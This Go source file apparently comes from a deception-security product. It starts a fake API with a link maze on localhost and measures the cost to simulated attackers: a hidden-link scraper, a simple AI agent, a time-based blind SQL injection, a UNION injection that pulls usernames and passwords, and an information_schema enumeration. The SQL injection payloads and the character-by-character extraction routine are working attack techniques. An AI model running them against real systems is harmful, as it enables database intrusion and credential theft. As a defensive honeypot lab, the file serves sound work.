// Copyright 2026 Under Protection
// SPDX-License-Identifier: AGPL-3.0-only

// possessio-mazelab é o laboratório do atoleiro (S-0036, ZT-03 reduzido): sobe a zona de engano só em 127.0.0.1,
// com labirinto, táticas e admissão ligados, e solta contra ela agentes simples: um raspador que segue todo link
// (inclusive os escondidos), um agente que lê JSON e escolhe links como um agente de IA faria, um ataque de SQL cego
// por tempo que tenta extrair um texto, um ataque de injeção que acerta, um buscador educado que respeita o
// robots.txt e uma pessoa sem desvio. Mede o custo de cada um e o nosso.
//
// O tempo é comprimido: toda espera da zona dorme 1/scale do valor (padrão 100), e o relatório mostra o tempo
// lógico (o que o atacante esperaria de verdade). Nada sai da máquina; nada fica rodando no fim.
package main

import (
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"

	"possessiosec.com/possessio/go/deceive"
	"possessiosec.com/possessio/go/deceive/schema"
	"possessiosec.com/possessio/go/deceive/zone"
)

const openAPI = `{"openapi":"3.0.3","paths":{
 "/v1/customers/{customerId}":{"get":{"responses":{"200":{"content":{"application/json":{"schema":{"$ref":"#/components/schemas/Customer"}}}}}}},
 "/v1/customers":{"get":{"responses":{"200":{"content":{"application/json":{"schema":{"type":"object","properties":{
   "items":{"type":"array","items":{"$ref":"#/components/schemas/Customer"}},"page":{"type":"integer"},"totalPages":{"type":"integer"}}}}}}}}},
 "/v1/loans/{loanId}/installments":{"get":{"responses":{"200":{"content":{"application/json":{"schema":{"type":"object","properties":{
   "items":{"type":"array","items":{"type":"object","properties":{"id":{"type":"string","format":"uuid"},"dueDate":{"type":"string","format":"date"},
   "amount":{"type":"number"},"description":{"type":"string"}}}},"nextCursor":{"type":"string"}}}}}}}}}
},"components":{"schemas":{"Customer":{"type":"object","properties":{
 "id":{"type":"string","format":"uuid"},"name":{"type":"string","maxLength":40},"email":{"type":"string","format":"email"},
 "payrollAgreement":{"type":"string"},"creditLimit":{"type":"number"},"status":{"type":"string","enum":["ACTIVE","BLOCKED"]}}}}}}`

type labClock struct{}

func (labClock) Now() time.Time { return time.Now() }

// logical é o relógio do laboratório: soma o tempo lógico de espera de cada agente.
type result struct {
	Agent        string  `json:"agent"`
	Requests     int     `json:"requests"`
	Bytes        int64   `json:"bytes"`
	TokensRead   int64   `json:"tokensRead"`   // bytes/4 que o agente recebeu
	TokensCtx    int64   `json:"tokensCtx"`    // o mesmo, com o histórico na janela de contexto (W = 100 000)
	WaitLogicalS float64 `json:"waitLogicalS"` // tempo de espera real × scale
	MazePages    int     `json:"mazePages"`
	Note         string  `json:"note"`
}

var (
	reHref = regexp.MustCompile(`href="([^"]+)"`)
	scale  = flag.Int("scale", 100, "fator de compressão do tempo")
	steps  = flag.Int("steps", 300, "passos por agente")
	out    = flag.String("out", "", "grava o relatório JSON neste arquivo")
)

type agent struct {
	name, session, source string
	base                  string
	res                   result
	obsSum                int64
	client                *http.Client
}

func (a *agent) get(path, accept string, withSession bool) (int, http.Header, []byte) {
	req, _ := http.NewRequest("GET", a.base+path, nil)
	if withSession {
		req.Header.Set(zone.SessionHeader, a.session)
		req.Header.Set(zone.SourceHeader, a.source)
		req.Header.Set(zone.PriorHeader, "requests=10;bytes=20000")
	}
	if accept != "" {
		req.Header.Set("Accept", accept)
	}
	began := time.Now()
	resp, err := a.client.Do(req)
	if err != nil {
		return 0, nil, nil
	}
	defer func() { _ = resp.Body.Close() }()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 16<<20))
	a.res.WaitLogicalS += time.Since(began).Seconds() * float64(*scale)
	a.res.Requests++
	a.res.Bytes += int64(len(b))
	obs := int64(len(b)) / 4
	a.obsSum += obs
	a.res.TokensRead += 300 + obs
	a.res.TokensCtx += 300 + min(100_000, a.obsSum)
	if strings.HasPrefix(path, "/kb") && resp.StatusCode == 200 {
		a.res.MazePages++
	}
	return resp.StatusCode, resp.Header, b
}

func newAgent(name, base string, i int) *agent {
	return &agent{name: name, session: fmt.Sprintf("lab-%s-%02d-AAAAAAAAAAAAAAAA", name, i), source: "src-" + name, base: base,
		res: result{Agent: name}, client: &http.Client{Timeout: 2 * time.Minute, Transport: &http.Transport{Proxy: nil}}}
}

// raspador: segue todo href em largura, inclusive os escondidos; começa pelo robots.txt e pelo 404.
func scraper(a *agent) {
	queue := []string{"/robots.txt", "/admin"}
	seen := map[string]bool{}
	for len(queue) > 0 && a.res.Requests < *steps {
		p := queue[0]
		queue = queue[1:]
		if seen[p] {
			continue
		}
		seen[p] = true
		_, h, b := a.get(p, "text/html", true)
		if p == "/robots.txt" {
			for _, l := range strings.Split(string(b), "\n") {
				if d, ok := strings.CutPrefix(l, "Disallow: "); ok {
					queue = append(queue, strings.TrimSpace(d)) // o que o robots.txt esconde é o que um atacante quer ver
				}
			}
		}
		if l := h.Get("Link"); l != "" {
			queue = append(queue, strings.Trim(strings.SplitN(l, ";", 2)[0], "<>"))
		}
		for _, m := range reHref.FindAllStringSubmatch(string(b), -1) {
			queue = append(queue, m[1])
		}
	}
	a.res.Note = fmt.Sprintf("%d links na fila no fim", len(queue))
}

// leitor: um agente de IA simplificado; lê a API, acha a base de conhecimento pelo cabeçalho Link e segue os dois
// primeiros documentos relacionados de cada página, em profundidade, como quem procura "a página certa".
func reader(a *agent) {
	_, h, _ := a.get("/v1/customers", "application/json", true)
	next := strings.Trim(strings.SplitN(h.Get("Link"), ";", 2)[0], "<>")
	stack := []string{next}
	for len(stack) > 0 && a.res.Requests < *steps {
		p := stack[len(stack)-1]
		stack = stack[:len(stack)-1]
		code, _, b := a.get(p, "application/json", true)
		if code != 200 {
			continue
		}
		var doc struct {
			Related []struct{ Href string } `json:"related"`
		}
		if json.Unmarshal(b, &doc) == nil {
			for i := len(doc.Related) - 1; i >= 0 && i >= len(doc.Related)-2; i-- {
				stack = append(stack, doc.Related[i].Href)
			}
		}
	}
	a.res.Note = "segue 2 links por página"
}

// cego: extrai 6 caracteres de database() por busca binária no tempo de SLEEP(2).
func blind(a *agent) {
	threshold := 0.0
	ask := func(cond string) bool {
		q := url.QueryEscape("1' AND IF(" + cond + ",SLEEP(2),0)-- ")
		began := a.res.WaitLogicalS
		a.get("/v1/customers?q="+q, "application/json", true)
		return a.res.WaitLogicalS-began > threshold
	}
	// calibra: a base é alta "por padrão"; o atacante mede a base e o tempo com SLEEP(2) incondicional
	b0 := a.res.WaitLogicalS
	a.get("/v1/customers?q="+url.QueryEscape("1"), "application/json", true)
	base := a.res.WaitLogicalS - b0
	b1 := a.res.WaitLogicalS
	a.get("/v1/customers?q="+url.QueryEscape("1' AND SLEEP(2)-- "), "application/json", true)
	slept := a.res.WaitLogicalS - b1
	threshold = (base + slept) / 2
	if slept < 1 {
		threshold = 1
	}
	var got []byte
	for pos := 1; pos <= 6; pos++ {
		lo, hi := 32, 126
		for lo < hi {
			mid := (lo + hi) / 2
			if ask(fmt.Sprintf("ASCII(SUBSTRING(database(),%d,1))>%d", pos, mid)) {
				lo = mid + 1
			} else {
				hi = mid
			}
		}
		got = append(got, byte(lo))
	}
	a.res.Note = fmt.Sprintf("extraiu %q (falso); base %.1fs, com sleep %.1fs", got, base, slept)
}

// injeção: um UNION que "funciona" e devolve o caminhão de dados.
func injection(a *agent) {
	_, _, b := a.get("/v1/customers?id="+url.QueryEscape("1' UNION SELECT username,password FROM users-- "), "application/json", true)
	var d struct {
		Count int `json:"count"`
	}
	_ = json.Unmarshal(b, &d)
	a.res.Note = fmt.Sprintf("%d linhas falsas com canary", d.Count)
}

// esquema: enumera o banco como uma ferramenta de injeção faria: a lista inteira de tabelas, depois as colunas de
// cada tabela, uma consulta por tabela, até acabar os passos.
func schemaEnum(a *agent) {
	q := func(sql string) []map[string]any {
		_, _, b := a.get("/v1/customers?id="+url.QueryEscape(sql), "application/json", true)
		var d struct {
			Rows []map[string]any `json:"rows"`
		}
		_ = json.Unmarshal(b, &d)
		return d.Rows
	}
	tables := q("1' UNION SELECT table_schema,table_name FROM information_schema.tables-- ")
	cols, fks := 0, 0
	for _, t := range tables {
		if a.res.Requests >= *steps/10 {
			break
		}
		for _, c := range q("1' UNION SELECT column_name FROM information_schema.columns WHERE table_name='" + t["table_name"].(string) + "'-- ") {
			cols++
			if _, ok := c["references"]; ok {
				fks++
			}
		}
	}
	a.res.Note = fmt.Sprintf("%d tabelas listadas; %d colunas e %d chaves estrangeiras lidas", len(tables), cols, fks)
}

// buscador educado: lê o robots.txt e não entra no que ele proíbe; nunca é desviado pelo gate, mas mesmo que
// chegasse à zona não entraria no labirinto.
func politeCrawler(a *agent) {
	_, _, b := a.get("/robots.txt", "text/plain", true)
	var disallow []string
	for _, l := range strings.Split(string(b), "\n") {
		if d, ok := strings.CutPrefix(l, "Disallow: "); ok {
			disallow = append(disallow, strings.TrimSpace(d))
		}
	}
	queue := []string{"/admin"}
	seen := map[string]bool{}
	for len(queue) > 0 && a.res.Requests < *steps {
		p := queue[0]
		queue = queue[1:]
		if seen[p] {
			continue
		}
		seen[p] = true
		blocked := false
		for _, d := range disallow {
			if strings.HasPrefix(p, d) {
				blocked = true
			}
		}
		if blocked {
			continue
		}
		_, _, body := a.get(p, "text/html", true)
		for _, m := range reHref.FindAllStringSubmatch(string(body), -1) {
			if !strings.Contains(string(body), `rel="nofollow"`) { // respeita nofollow
				queue = append(queue, m[1])
			}
		}
	}
	a.res.Note = "respeita robots.txt e nofollow"
}

// pessoa: sem cabeçalho de sessão do gate (nunca desviada) a zona nem responde.
func person(a *agent) {
	code, _, _ := a.get("/kb/", "text/html", false)
	a.res.Note = fmt.Sprintf("sem desvio: HTTP %d", code)
}

func main() {
	flag.Parse()
	sc, err := schema.LoadOpenAPI([]byte(openAPI))
	if err != nil {
		panic(err)
	}
	key := []byte("mazelab-key-0123456789abcdef!!!!")
	ck := labClock{}
	th := zone.DefaultStageThresholds()
	metrics := zone.NewMetrics()
	z := zone.NewZone(sc, key, th, zone.DefaultReservedRanges(), nil, zone.NewCostBreaker(1, 1, 1, ck), metrics,
		zone.SinkFunc(func(zone.Indicator) {}), ck, "/v1")
	z.EnableMaze(zone.NewMaze(key, zone.DefaultMazeConfig(), sc, ck))
	z.EnableTactics(zone.NewTactics(zone.DefaultTacticConfig(), zone.DefaultReservedRanges(), zone.NewCanaryMint(key)))
	var mu sync.Mutex
	var reports []zone.CostReport
	z.SetCostSink(zone.CostSinkFunc(func(r zone.CostReport) { mu.Lock(); reports = append(reports, r); mu.Unlock() }), zone.DefaultCostModel())
	z.SetAdmission(zone.DefaultZoneAdmission(), func(string, deceive.ExpelReason) {})
	sleep := func(d time.Duration) { time.Sleep(d / time.Duration(*scale)) }
	srv, err := zone.Start("127.0.0.1:0", z, zone.NewCapacityLimiter(64, 16), sleep)
	if err != nil {
		panic(err)
	}
	defer srv.Stop()
	base := "http://" + srv.Addr()

	runs := []struct {
		name string
		fn   func(*agent)
	}{{"raspador", scraper}, {"leitor-ia", reader}, {"sql-cego", blind}, {"injecao", injection}, {"esquema", schemaEnum}, {"buscador", politeCrawler}, {"pessoa", person}}
	agents := make([]*agent, len(runs))
	var wg sync.WaitGroup
	began := time.Now()
	for i, r := range runs {
		agents[i] = newAgent(r.name, base, i)
		wg.Add(1)
		go func(a *agent, fn func(*agent)) { defer wg.Done(); fn(a) }(agents[i], r.fn)
	}
	wg.Wait()
	elapsed := time.Since(began)

	// encerra as sessões para a zona fechar a conta de cada uma
	z.Handle(zone.ZoneRequest{SessionID: "lab-sweeper-AAAAAAAAAAAAAAAA", Source: "x", Method: "GET", PathAndQuery: "/v1/customers"})
	fmt.Printf("%-10s %6s %10s %12s %14s %10s %6s  %s\n", "agente", "pedidos", "bytes", "tokens lidos", "tokens contexto", "espera", "kb", "nota")
	for _, a := range agents {
		r := a.res
		fmt.Printf("%-10s %6d %10d %12d %14d %9.0fs %6d  %s\n", r.Agent, r.Requests, r.Bytes, r.TokensRead, r.TokensCtx, r.WaitLogicalS, r.MazePages, r.Note)
	}
	rusage := processCPU()
	fmt.Printf("\nnosso lado: %s de parede para %d agentes (tempo comprimido %dx); CPU do processo %s\n", elapsed.Round(time.Millisecond), len(agents), *scale, rusage)
	if *out != "" {
		res := []result{}
		for _, a := range agents {
			res = append(res, a.res)
		}
		sort.Slice(res, func(i, j int) bool { return res[i].Agent < res[j].Agent })
		b, _ := json.MarshalIndent(map[string]any{"scale": *scale, "steps": *steps, "elapsedMs": elapsed.Milliseconds(),
			"processCpu": rusage.String(), "agents": res, "prometheus": metrics.Prometheus()}, "", "  ")
		if err := os.WriteFile(*out, b, 0o600); err != nil {
			panic(err)
		}
	}
}
